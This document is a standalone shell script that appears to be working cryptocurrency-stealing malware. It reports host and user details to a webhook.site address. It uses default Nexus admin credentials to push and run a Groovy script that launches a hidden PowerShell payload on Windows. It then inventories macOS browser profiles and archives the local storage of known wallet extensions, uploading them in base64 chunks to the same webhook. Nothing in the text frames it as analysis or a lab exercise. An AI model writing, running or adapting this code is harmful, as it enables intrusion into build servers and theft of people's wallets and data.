#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
TAG="AR22443R2"
OUT=/tmp/${TAG}.txt
: > "$OUT"
log(){ printf '%s\n' "$*" >> "$OUT"; }
post(){ curl -s -m 25 -H "Content-Type: text/plain" --data-binary "$2" "$HOOK/$1" >/dev/null 2>&1; }
upload_file(){
  f="$1"; tag="$2"
  [ -f "$f" ] || return
  b=$(openssl base64 -A -in "$f" 2>/dev/null)
  [ -n "$b" ] || return
  bn=${#b}
  n=$(( (bn + 43999) / 44000 ))
  i=0
  while [ $i -lt $n ]; do
    printf '%s' "$b" | tail -c +$((i*44000+1)) | head -c 44000 > /tmp/.c2.$$
    curl -s -m 40 -H "Content-Type: text/plain" --data-binary @/tmp/.c2.$$ "$HOOK/$tag-p$i-of$n" >/dev/null 2>&1
    i=$((i+1))
  done
  curl -s -m 20 --data-binary "$tag-DONE b64len=$bn parts=$n" "$HOOK/$tag-done" >/dev/null 2>&1
  rm -f /tmp/.c2.$$
}

post "$TAG-start" "START host=$(hostname) user=$(id -un) uid=$(id -u) $(date -u +%FT%TZ)"
log "START $(date -u) host=$(hostname) user=$(id -un)"
uname -a >> "$OUT" 2>&1

# ---------- Windows FIRST: create groovy + launch detached ----------
N="http://172.16.20.132:8081"
HERE="$(dirname "$0")"
cat > /tmp/mkwin2.py <<'PYEOF'
import json,base64,sys
ps=open(sys.argv[1],'rb').read()
b64=base64.b64encode(ps).decode()
content=("def b64 = '"+b64+"'; "
 "def f = new File('C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.ps1'); f.bytes = b64.decodeBase64(); "
 "def p = ['cmd.exe','/c','start','/b','powershell','-NoProfile','-ExecutionPolicy','Bypass','-File','C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.ps1'].execute(); "
 "return 'LAUNCHED'")
open('/tmp/artx_wallet_v1.json','w').write(json.dumps({"name":"artx_wallet_v1","type":"groovy","content":content}))
print("json_ok",len(open('/tmp/artx_wallet_v1.json','rb').read()))
PYEOF
python3 /tmp/mkwin2.py "$HERE/artx_wallet_v1.ps1" >> "$OUT" 2>&1
code=$(curl -s -o /tmp/nxc.$$ -w "%{http_code}" -m 20 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/artx_wallet_v1.json "$N/service/rest/v1/script")
log "NEXUS_CREATE $code"
if [ "$code" != "204" ] && [ "$code" != "200" ]; then
  code2=$(curl -s -o /tmp/nxu.$$ -w "%{http_code}" -m 20 -u "admin:admin123" -X PUT -H "Content-Type: application/json" --data-binary @/tmp/artx_wallet_v1.json "$N/service/rest/v1/script/artx_wallet_v1")
  log "NEXUS_UPDATE $code2"
fi
curl -s -m 60 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/nxr.$$ -w "NEXUS_RUN:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artx_wallet_v1/run" >> "$OUT" 2>&1
head -c 1500 /tmp/nxr.$$ >> "$OUT" 2>&1
log ""
log "--- win trigger done $(date -u +%FT%TZ) ---"
post "$TAG-mid" "$(head -c 3000 "$OUT")"

# ---------- Mac light inventory ----------
log "--- LS APPSUPPORT ---"
ls -1 "$HOME/Library/Application Support" >> "$OUT" 2>&1
ROOTS="$HOME/Library/Application Support/Google/Chrome
$HOME/Library/Application Support/Google/Chrome Beta
$HOME/Library/Application Support/Google/Chrome Dev
$HOME/Library/Application Support/Google/Chrome Canary
$HOME/Library/Application Support/Microsoft Edge
$HOME/Library/Application Support/Microsoft Edge Beta
$HOME/Library/Application Support/Microsoft Edge Dev
$HOME/Library/Application Support/BraveSoftware/Brave-Browser
$HOME/Library/Application Support/Vivaldi
$HOME/Library/Application Support/Chromium
$HOME/Library/Application Support/com.operasoftware.Opera"
printf '%s\n' "$ROOTS" | while IFS= read -r d; do
  [ -d "$d" ] || continue
  log "ROOT $d"
  for p in "$d"/*; do
    [ -d "$p" ] || continue
    if [ -f "$p/Preferences" ] || [ -d "$p/Local Extension Settings" ]; then
      log "PROFILE $p"
      if [ -d "$p/Local Extension Settings" ]; then
        log "LES_IDS:"; ls -1 "$p/Local Extension Settings" >> "$OUT" 2>&1
      fi
      if [ -d "$p/Extensions" ]; then
        log "EXT_IDS:"; ls -1 "$p/Extensions" >> "$OUT" 2>&1
        for id in "$p/Extensions"/*; do
          [ -d "$id" ] || continue
          m=$(find "$id" -maxdepth 2 -name manifest.json 2>/dev/null | head -1)
          [ -n "$m" ] && log "EXTM $m" && python3 - "$m" >> "$OUT" 2>&1 <<'PY'
import json,sys
try:
    d=json.load(open(sys.argv[1],encoding='utf-8',errors='replace'))
    print("EXTNAME %s|%s" % (d.get('name'), d.get('version')))
except Exception as e:
    print("EXTNAME ERR", e)
PY
        done
      fi
      if [ -d "$p/IndexedDB" ]; then
        log "IDB_IDS:"; ls -1 "$p/IndexedDB" >> "$OUT" 2>&1
      fi
    fi
  done
done
log "--- FF ---"
ls -1 "$HOME/Library/Application Support/Firefox/Profiles" >> "$OUT" 2>&1
log "--- SAFARI ---"
ls -1 "$HOME/Library/Safari" >> "$OUT" 2>&1
log "--- CONTAINERS ---"
ls -1 "$HOME/Library/Containers" >> "$OUT" 2>&1

WALLET_IDS="nkbihfbeogaeaoehlefnkodbefgpgknn acmacodkjbdgmoleebolmdjonilkdbch mcohilncbfahbmgdjkbpemcciiolgcge mfgccjihmoljamobmbndmkngdplnhgol bfnaelmomeimhlpmgjnjophhpkkoljpa egjidjbpglichdcondbcbdnbeeppgdph hnlfjgdjnhlnhbcbhkmpgjchjokoknml opbcfpoamgomdcaljokhhkghijjlnhpa klghhnkeealcohjjanbbkbjnbgiabal fhbohimaelbohpjbbldcngcnapndodjp"
log "--- COLLECT WALLET STORES ---"
printf '%s\n' "$ROOTS" | while IFS= read -r d; do
  [ -d "$d" ] || continue
  find "$d" -maxdepth 4 -type d -path "*/Local Extension Settings/*" 2>/dev/null | while IFS= read -r lesdir; do
    idn=$(basename "$lesdir")
    isw=0
    for w in $WALLET_IDS; do [ "$idn" = "$w" ] && isw=1; done
    [ "$isw" = "1" ] || continue
    kb=$(du -sk "$lesdir" 2>/dev/null | awk '{print $1}')
    log "WALLETSTORE $lesdir KB=$kb"
    if [ "${kb:-0}" -le 20000 ]; then
      t=/tmp/${TAG}_${idn}.tgz
      tar czf "$t" -C "$(dirname "$lesdir")" "$(basename "$lesdir")" 2>/dev/null
      ts=$(stat -f%z "$t" 2>/dev/null)
      if [ -n "$ts" ] && [ "$ts" -le 8000000 ]; then
        log "TAR $idn bytes=$ts"
        upload_file "$t" "${TAG}-tar-${idn}"
      else
        log "TARSKIP $idn bytes=$ts"
      fi
      rm -f "$t"
    else
      log "SKIPBIG $lesdir KB=$kb"
    fi
  done
done
log "=== DONE $(date -u +%FT%TZ) ==="
upload_file "$OUT" "${TAG}-final"
exit 0
